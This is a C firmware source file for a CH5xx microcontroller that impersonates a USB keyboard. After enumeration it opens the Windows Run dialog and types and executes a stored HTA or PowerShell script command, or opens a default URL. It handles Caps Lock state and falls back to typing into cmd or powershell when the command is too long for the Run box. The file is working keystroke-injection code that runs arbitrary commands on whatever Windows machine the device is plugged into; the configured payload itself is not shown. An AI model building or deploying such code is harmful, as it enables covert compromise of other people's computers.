#include <stdint.h>
#include "include/ch5xx.h"
#include "USBHIDKeyboard.h"
#include "FirmwareGenerated.h"
#include "FirmwareConfig.h"
#include "FirmwareActions.h"

#if defined(__SDCC)
#pragma save
#endif

void delayMicroseconds(uint16_t us);

static const __code char firmwareCmd[] = "cmd";
static const __code char firmwarePowerShell[] = "powershell";
static const __code char firmwareDefaultUrl[] = FW_DEFAULT_URL;

static void firmwareDelayMs(uint16_t milliseconds)
{
    while (milliseconds > 0) {
        delayMicroseconds(1000);
        USB_CheckBootloader();
        milliseconds--;
    }
}

static void firmwareTap(uint8_t key)
{
    Keyboard_press(key);
    firmwareDelayMs(12);
    Keyboard_release(key);
    firmwareDelayMs(8);
}

static void firmwareTypeChar(uint8_t value, uint8_t capsLockOn)
{
    if (capsLockOn) {
        if (value >= (uint8_t)'a' && value <= (uint8_t)'z') {
            Keyboard_press(KEY_LEFT_SHIFT);
            firmwareDelayMs(12);
            firmwareTap(value);
            Keyboard_release(KEY_LEFT_SHIFT);
            firmwareDelayMs(8);
            return;
        }
        if (value >= (uint8_t)'A' && value <= (uint8_t)'Z') {
            value = (uint8_t)(value - (uint8_t)'A' + (uint8_t)'a');
        }
    }
    firmwareTap(value);
}

static void firmwareTypeText(const __code uint8_t *text, uint16_t length, uint8_t capsLockOn)
{
    uint16_t index;
    for (index = 0; index < length; index++) {
        firmwareTypeChar(text[index], capsLockOn);
    }
}

static void firmwareTypeAscii(const __code char *text, uint8_t capsLockOn)
{
    while (*text != 0) {
        firmwareTypeChar((uint8_t)(*text), capsLockOn);
        text++;
    }
}

static void firmwareOpenWindowsRun(void)
{
    Keyboard_press(KEY_LEFT_GUI);
    firmwareDelayMs(20);
    Keyboard_press((uint8_t)'r');
    firmwareDelayMs(20);
    Keyboard_release((uint8_t)'r');
    firmwareDelayMs(20);
    Keyboard_release(KEY_LEFT_GUI);
    firmwareDelayMs(60);
}

void FirmwareActions_RunOnce(void)
{
    FirmwareRequest request;
    uint8_t capsLockOn;

    FirmwareConfig_Read(&request);

    /* Leave the host time to finish binding the keyboard after enumeration. */
    firmwareDelayMs(1700);
    Keyboard_releaseAll();
    capsLockOn = (Keyboard_getLEDStatus() & 0x02U) ? 1U : 0U;

    firmwareOpenWindowsRun();

    if (request.action == FW_ACTION_SCRIPT) {
        firmwareDelayMs(500);
        if (request.length <= FW_RUN_COMMAND_LIMIT) {
            /* HTA must run on Windows 7 even without PowerShell. Both command
             * forms go straight into the Run box while they fit. */
            firmwareTypeText(request.data, request.length, capsLockOn);
            firmwareDelayMs(250);
            firmwareTap(KEY_RETURN);
        } else {
            /* Win+R truncates longer input. HTA uses cmd so Windows 7 does not
             * depend on PowerShell; PS1 uses the PowerShell host it already
             * needs. The full command is then entered at that prompt. */
            if (request.format == FW_FORMAT_HTA) {
                firmwareTypeAscii(firmwareCmd, capsLockOn);
                firmwareDelayMs(150);
                firmwareTap(KEY_RETURN);
                firmwareDelayMs(1500);
            } else {
                firmwareTypeAscii(firmwarePowerShell, capsLockOn);
                firmwareDelayMs(150);
                firmwareTap(KEY_RETURN);
                firmwareDelayMs(3000);
            }
            firmwareTypeText(request.data, request.length, capsLockOn);
            firmwareDelayMs(300);
            firmwareTap(KEY_RETURN);
        }
    } else {
        firmwareDelayMs(500);
        firmwareTypeAscii(firmwareDefaultUrl, capsLockOn);
        firmwareDelayMs(350);
        firmwareTap(KEY_RETURN);
    }

    firmwareDelayMs(500);
    Keyboard_releaseAll();
}

#if defined(__SDCC)
#pragma restore
#endif
